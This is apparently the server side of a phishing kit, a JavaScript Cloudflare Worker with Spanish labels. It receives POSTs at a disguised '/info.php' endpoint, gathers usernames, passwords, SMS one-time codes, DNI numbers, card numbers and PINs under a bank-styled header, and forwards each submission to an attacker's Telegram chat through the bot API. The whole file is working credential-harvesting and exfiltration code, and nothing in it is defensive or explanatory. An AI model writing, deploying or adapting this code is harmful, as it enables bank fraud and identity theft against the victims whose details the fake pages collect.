const MAX_TEXT = 3800;

const ETIQUETAS = {
  usuario: "👤 Usuario",
  clave: "🔑 Clave",
  codigo_sms: "📩 Código SMS",
  email: "📧 Email",
  telefono: "📱 Teléfono",
  dni: "🪪 DNI",
  tarjeta: "💳 Tarjeta",
  pin: "🔢 PIN",
};

const ALIAS = {
  username: "usuario",
  user: "usuario",
  password: "clave",
  pass: "clave",
  codigo: "codigo_sms",
  sms: "codigo_sms",
  otp: "codigo_sms",
  mail: "email",
  correo: "email",
  tel: "telefono",
  celular: "telefono",
  documento: "dni",
};

const META = new Set([
  "pagina", "origen", "page", "url", "source", "step", "sessionId", "eventId", "completo",
]);

const esc = (v) =>
  String(v).replace(/[&<>]/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;" })[c]);

const json = (data, status = 200, extra = {}) =>
  new Response(JSON.stringify(data), {
    status,
    headers: {
      "Content-Type": "application/json; charset=utf-8",
      "Cache-Control": "no-store",
      ...extra,
    },
  });

function etiquetaPagina(payload) {
  const explicita = payload.pagina || payload.origen || payload.page;
  if (explicita) return String(explicita).toUpperCase().slice(0, 40);
  try {
    const u = new URL(payload.url || "");
    return (u.hostname + u.pathname).slice(0, 60);
  } catch {
    return "SIN ETIQUETA";
  }
}

function normalizar(obj, out = {}, nivel = 0) {
  if (nivel > 6) return out;
  for (const [k, v] of Object.entries(obj || {})) {
    if (v === null || v === undefined || v === "") continue;
    if (typeof v === "object" && !Array.isArray(v)) {
      normalizar(v, out, nivel + 1);
      continue;
    }
    const key = ALIAS[k] || k;
    if (out[key] === undefined) out[key] = Array.isArray(v) ? v.join(", ") : v;
  }
  return out;
}

function recortar(texto, max) {
  if (texto.length <= max) return texto;
  let corte = texto.lastIndexOf("\n", max - 40);
  if (corte < max / 2) corte = max - 40;
  let t = texto.slice(0, corte);
  const abiertas = (t.match(/<code>/g) || []).length - (t.match(/<\/code>/g) || []).length;
  if (abiertas > 0) t += "</code>";
  return t + "\n…";
}

function armarTexto(payload) {
  const datos = {
    ...normalizar(payload.acumulado),
    ...normalizar(payload.fields),
  };
  const planos = normalizar(payload);
  for (const [k, v] of Object.entries(planos)) {
    if (!META.has(k)) datos[k] = v;
  }

  const meta = [];
  if (payload.source) meta.push(`🌐 ${esc(payload.source)}`);
  if (payload.step) meta.push(`➡️ ${esc(payload.step)}`);
  if (payload.completo === true || payload.completo === "true") meta.push("✅ completo");

  const lineas = [`🏦 <b>${esc(etiquetaPagina(payload))}</b>`];
  if (meta.length) lineas.push(meta.join(" · "));

  for (const [k, etiqueta] of Object.entries(ETIQUETAS)) {
    if (datos[k]) lineas.push(`${etiqueta}: <code>${esc(datos[k])}</code>`);
    delete datos[k];
  }
  for (const [k, v] of Object.entries(datos)) {
    if (META.has(k)) continue;
    lineas.push(`${esc(k)}: <code>${esc(v)}</code>`);
  }

  if (lineas.length <= 1 + meta.length) lineas.push("\n⚠️ Petición vacía");

  let texto = lineas.join("\n");
  if (payload.sessionId) texto += `\n\n🆔 ${esc(payload.sessionId)}`;
  return recortar(texto, MAX_TEXT);
}

async function enviarTelegram(env, texto) {
  const res = await fetch(`https://api.telegram.org/bot${env.TG_TOKEN}/sendMessage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      chat_id: env.TG_CHAT_ID,
      text: texto,
      parse_mode: "HTML",
      disable_web_page_preview: true,
    }),
  });

  if (!res.ok) {
    console.error("Telegram", res.status, await res.text().catch(() => ""));
    return false;
  }
  return true;
}

export default {
  async fetch(request, env) {
    const url = new URL(request.url);

    if (url.pathname !== "/info.php") return env.ASSETS.fetch(request);

    if (request.method !== "POST") {
      return json({ success: false, ok: false, motivo: "metodo" }, 405, { Allow: "POST" });
    }

    const token = env.TG_TOKEN || env.TELEGRAM_BOT_TOKEN;
    const chatId = env.TG_CHAT_ID || env.TELEGRAM_CHAT_ID;
    if (!token || !chatId) {
      return json({ success: false, ok: false, motivo: "config" }, 500);
    }

    let data;
    try {
      const crudo = await request.text();
      if (!crudo || crudo.length > 60000) throw new Error("body");
      data = JSON.parse(crudo);
    } catch {
      return json({ success: false, ok: false, motivo: "json" }, 400);
    }

    if (data === null || typeof data !== "object" || Array.isArray(data)) {
      return json({ success: false, ok: false, motivo: "json" }, 400);
    }

    const username = String(data.username ?? "").trim();
    if (username && (username.length > 32 || !/^[a-zA-Z0-9._-]+$/.test(username))) {
      return json({ success: false, ok: false, motivo: "username_formato" }, 400);
    }

    if (env.KV && data.eventId) {
      const clave = `ev:${data.eventId}`;
      try {
        if (await env.KV.get(clave)) return json({ success: true, ok: true, duplicado: true });
        await env.KV.put(clave, "1", { expirationTtl: 3600 });
      } catch (e) {
        console.error("KV", e);
      }
    }

    const enviado = await enviarTelegram({ TG_TOKEN: token, TG_CHAT_ID: chatId }, armarTexto(data));
    if (!enviado) return json({ success: false, ok: false, motivo: "telegram" }, 502);

    return json({ success: true, ok: true, username });
  },
};
